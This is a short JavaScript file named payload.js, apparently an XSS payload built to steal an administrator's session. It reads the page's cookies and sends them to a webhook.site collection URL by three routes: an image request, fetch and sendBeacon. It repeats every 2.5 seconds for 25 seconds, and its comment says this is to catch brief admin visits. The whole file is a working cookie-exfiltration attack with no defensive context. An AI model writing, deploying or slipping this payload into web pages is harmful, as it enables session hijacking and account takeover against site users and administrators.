// payload.js — robust exfil (tries Image, fetch, sendBeacon, repeats)
(function(){
  try {
    var u = "https://webhook.site/13eeab9c-20ef-42fb-8fd1-7fd6b5907c5f/?c=";
    function p(){
      try { new Image().src = u + encodeURIComponent(document.cookie); } catch(e){}
      try { fetch(u + encodeURIComponent(document.cookie), { method: 'GET', mode: 'no-cors' }); } catch(e){}
      try { if (navigator && navigator.sendBeacon) navigator.sendBeacon(u + encodeURIComponent(document.cookie)); } catch(e){}
    }
    // Try immediately and repeat for 25 seconds (more chance to catch short admin visits)
    p();
    var t = setInterval(p, 2500);
    setTimeout(function(){ clearInterval(t); }, 25000);
  } catch(e) {}
})();
